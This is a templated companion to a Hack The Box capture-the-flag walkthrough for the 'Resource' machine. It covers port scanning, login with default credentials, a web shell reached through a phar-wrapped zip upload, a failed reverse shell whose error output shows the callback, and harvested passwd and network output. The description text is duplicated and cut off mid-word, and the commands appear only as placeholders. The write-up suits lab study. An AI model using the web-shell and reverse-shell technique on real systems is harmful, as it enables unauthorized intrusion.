# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-59553045F82685CA`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Hard/Resource/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Resource/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, enumerate the ports and services 22/tcp ssh 80/tcp http 2222/tcp ssh(in this place, it would be wired) 2,enumerate the pages and web services by using the default credit 'test:test', we can just login and check these tickets. In this place, /admin.php and /uploads would be very attractive and we need to check the versions or vulners. Firstly, when we go to /admin.php, it redirect us to the /login.php. So we just login and use the /uploads to check our web shells or make reverse shell. http://itrc.ssg.htb/uploads/test.php?cmd=pwd So we can also try to upload the reverse shells to get www-data shell for us. In this place, we have known it only accept the zip archive, so we want to try to just upload the php file by using the burp But unluckily, we cannot only pass the front-base, there is still some restriction in the back-base. So let's try to execute our shell by other way. Fristly, w

## Concept

1, enumerate the ports and services 22/tcp ssh 80/tcp http 2222/tcp ssh(in this place, it would be wired) 2,enumerate the pages and web services by using the default credit 'test:test', we can just login and check these tickets. In this place, /admin.php and /uploads would be very attractive and we need to check the versions or vulners. Firstly, when we go to /admin.php, it redirect us to the /login.php. So we just login and use the /uploads to check our web shells or make reverse shell. http://itrc.ssg.htb/uploads/test.php?cmd=pwd So we can also try to upload the reverse shells to get www-data shell for us. In this place, we have known it only accept the zip archive, so we want to try to just upload the php file by using the burp But unluckily, we cannot only pass the front-base, there is still some restriction in the back-base. So let's try to execute our shell by other way. Fristly, w

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, burpsuite, file, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
.htpasswd               [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 21ms]
.htaccess               [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 22ms]
.hta                    [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 23ms]
admin.php               [Status: 200, Size: 46, Words: 7, Lines: 4, Duration: 24ms]
api                     [Status: 301, Size: 310, Words: 20, Lines: 10, Duration: 23ms]
assets                  [Status: 301, Size: 313, Words: 20, Lines: 10, Duration: 23ms]
index.php               [Status: 200, Size: 3120, Words: 291, Lines: 40, Duration: 54ms]
server-status           [Status: 403, Size: 277, Words: 20, Lines: 10, Duration: 19ms]
uploads                 [Status: 301, Size: 314, Words: 20, Lines: 10, Duration: 12ms]

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
**Warning**: Undefined variable $daemon in **phar:///var/www/itrc/uploads/5984bdcb9365435330857c3ce5600055a6bb727c.zip/shell.php** on line **184**  
WARNING: Failed to daemonise. This is quite common and not fatal.  
**Warning**: fsockopen(): Unable to connect to {target_ip}:443 (Connection refused) in **phar:///var/www/itrc/uploads/5984bdcb9365435330857c3ce5600055a6bb727c.zip/shell.php** on line **100**  
  
**Warning**: Undefined variable $daemon in **phar:///var/www/itrc/uploads/5984bdcb9365435330857c3ce5600055a6bb727c.zip/shell.php** on line **184**  
Connection refused (111)

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
eth0: flags=4163  mtu 1500
        inet {target_ip}  netmask {target_ip}  broadcast {target_ip}
        ether 02:42:ac:df:00:03  txqueuelen 0  (Ethernet)
        RX packets 5912  bytes 1459597 (1.3 MiB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 4641  bytes 790042 (771.5 KiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN     
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN     
tcp        0      0 localhost:43051         0.0.0.0:*               LISTEN     
tcp6       0      0 [::]:22                 [::]:*                  LISTEN     
udp        0      0 localhost:41576         0.0.0.0:*

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** msainristil:x:1000:1000::/home/msainristil:/bin/bash
zzinter:x:1001:1001::/home/zzinter:/bin/bash
support:x:1003:1003:,,,:/home/support:/bin/bash

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
} catch (PDOException $e) {
    die("Connection failed: " . $e->getMessage());

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Hard/Resource/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/Resource/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
